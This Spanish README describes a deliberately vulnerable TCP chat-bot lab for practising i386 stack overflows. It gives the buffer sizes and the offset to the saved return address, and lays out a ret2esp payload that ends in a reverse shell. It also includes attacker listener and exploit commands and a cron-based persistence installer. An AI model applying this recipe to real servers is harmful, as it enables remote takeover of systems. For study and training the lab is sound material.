# waifu_bot "pura" — Lab de buffer overflow SIN protocolo (i386)

Waifu bot **conversacional** por TCP donde **toda linea** del cliente pasa
por una lectura vulnerable. No hay comandos secretos, no hay palabra magica,
no hay nada que descubrir: **la superficie de ataque es el protocolo mismo**
— una linea de texto. Linea corta = conversa; linea larga = overflow de
pila real, como en todo servidor con un `recv`/`strcpy` mal acotado.

Hermano del lab [`buffer_overflow`](https://github.com/akthanon/waifu-bot-buffer-overflow)
(ahi la lectura vulnerable vive detras del comando no anunciado `secreto`,
puerto 9999). Acá no hay gate: puerto **9998**, y la waifu puede morir con
cualquier mensaje largo — más realista, más frágil: así son los servidores
vulnerables de verdad.

## Archivos

| Archivo | Rol |
|---|---|
| `waifu_bot_shell.cpp` | Fuente del servidor vulnerable (diálogo + overflow, TCP :9998) |
| `waifu_bot` | Binario compilado (ELF 32-bit i386 estático) — listo para correr |
| `build.sh` | Recompila el binario y **sincroniza las constantes del exploit** |
| `sync_offsets.py` | Extrae del binario: dirección del trampolín y offset del return |
| `exploit_reverse_waifu.py` | Exploit final (atacante → victima): el payload ES la primera línea |
| `handler_waifu.py` | Listener del atacante (recibe la shell y ejecuta comandos) |
| `setup_persistencia.sh` | Instalador de cron `@reboot` + arranca el supervisor (sin root) |
| `supervisar_waifu.sh` | Supervisor: relanza waifu_bot si muere (flock, una instancia) |
| `Dockerfile.atacante` + `simular_atacante_docker.sh` | Simula el ataque desde OTRA máquina |
| `.gitignore` | Excluye artefactos de runtime (log, lock) |

## Uso rápido

```bash
./build.sh                 # compila y sincroniza las constantes del exploit
./waifu_bot                # corre en 0.0.0.0:9998 (Ctrl-C para parar)
# o con persistencia (supervisor ahora + cron @reboot, sin root):
./setup_persistencia.sh
```

## Conversar

```
$ nc <IP-victima> 9998
Holisamiwis! Que tal?~ Soy tu waifu_bot uwu. Escribime cualquier cosa <3
> hola
Holisami wisuwwy~! Justo estaba pensando en vos >w<
> contame un chiste
¿Por que la pila esta triste? Porque la cargaron con demasiado peso... y un dia se rompio >w<
> te amo
Nyah~! Yo tambien te amo x1000 <3 *me sonrojo y tiro un 300 Internal Server Error*
> (manda una linea de 300 'A' sin payload y la waifu MUERE — ese es el bug)
```

## El overflow es verdadero

* **TODA** linea del cliente pasa por `leer_grande()`: un `recv()` de hasta
  ~420 bytes en un buffer de **256** de la pila — desbordamiento de todo
  estilo, con las mismas condiciones reales: sin canario, sin PIE, pila
  ejecutable, `-O0`, estático.
* Comportamiento según el largo de la línea (offsets con el frame actual;
  `build.sh` los recalcula solo):
  * **corta (< 256)**: la waifu conversa y nunca muere;
  * **mediana (256..287)**: pisa variables del frame / el saved EBP →
    comportamiento errático o muerte;
  * **desde 288**: controla el **saved EIP** → hijack deterministico en el
    `ret` de `leer_grande()`.
* Verificado: 300 bytes de basura sin payload → `Segmentation fault (core
  dumped)`; el supervisor (si está) la relanza en ~1s.
* Entre el `recv` y el `ret` no hay codigo que lea variables pisadas de
  forma peligrosa (la copia del texto esta acotada por constantes): la
  corrupcion se materializa **siempre** en el retorno.

## El exploit: ret2esp sin fugas

* El payload se manda como **la primera línea** — no hay protocolo que
  pedir: `[A*288][jmp *%esp][shellcode]` (390 bytes).
* Trampolín `jmp *%esp` **dentro del propio binario** (`waifu_jmp_esp`):
  al `ret`, EIP→trampolín y ESP→shellcode. La dirección es de CÓDIGO y el
  binario es estático + sin PIE → **fija en cualquier máquina y después de
  cualquier reinicio** (aunque ASLR esté encendido).
* **Cero información del stack** por el cliente (nada de DIAG): `build.sh`
  sincroniza `DEFAULT_RET`/`DEFAULT_GADGET` leyendo el binario con
  `nm`/`objdump` (`sync_offsets.py`) — una sola fuente de verdad.
* Shellcode i386 de 98 bytes: reverse shell → `lhost:lport`.

```bash
# atacante (otra máquina, o la misma):
./handler_waifu.py --lport 9444                                  # listener
./exploit_reverse_waifu.py --target <IP-victima> --lhost <IP-atacante>
```

Con `FD_CLOEXEC` en los sockets, el `execve` del exploit no deja shells
huérfanas: mientras la sesión está abierta no hay listener, y al cerrarla el
supervisor relanza la waifu.

## Simular al atacante desde OTRA máquina

```bash
./simular_atacante_docker.sh
```

Levanta un contenedor (imagen `waifu-atacante:latest`, pila TCP/IP propia)
que corre handler + exploit contra `172.17.0.1:9998` y usa **su propia IP**
como LHOST del shellcode — exactamente lo que haría un atacante remoto.

## Verificado en este lab

* `file waifu_bot` → ELF 32-bit i386 estático; `readelf -lW` → GNU_STACK RWE.
* Diálogo completo: hola / chiste / quien sos / gracias / despedida — todas
  responden y el servidor sobrevive a la conversación.
* Basura larga (300 bytes) sin payload → segfault real (core dumped).
* Exploit completo → reverse shell con `id` → `uid=1000(debian)`,
  `hostname`, `uname -a`, `pwd` — ejecución de comandos confirmada.

## Nota de toolchain (honestidad intelectual)

La toolchain de este lab (gcc 14.2, Debian) compila `return <dirección de
un array local>` como **0** — reproducido con un programa C mínimo, en C y
C++, i386 y x86_64 (¡y es lo contrario de lo que hace un gcc "normal"!).
Por eso `leer_grande()` copia la línea a una global en BSS (`g_ultima`) en
vez de devolver el puntero al frame; la copia es acotada (strnlen/memcpy con
constantes) y no toca la pila. **La vulnerabilidad (recv sin acotar) y el
ret2esp no dependen de este detalle**: con un gcc común el binario sería
idéntico salvo por esa copia.

## Persistencia (sin root)

`setup_persistencia.sh` instala una entrada `@reboot` en el crontab del
usuario (marcador `# waifu-bot-overflow-puro`) y deja el supervisor corriendo
(flock: una sola instancia; relanza en ~1s). Convive con la entrada del
proyecto hermano (marcadores distintos, puertos 9999/9998, locks propios).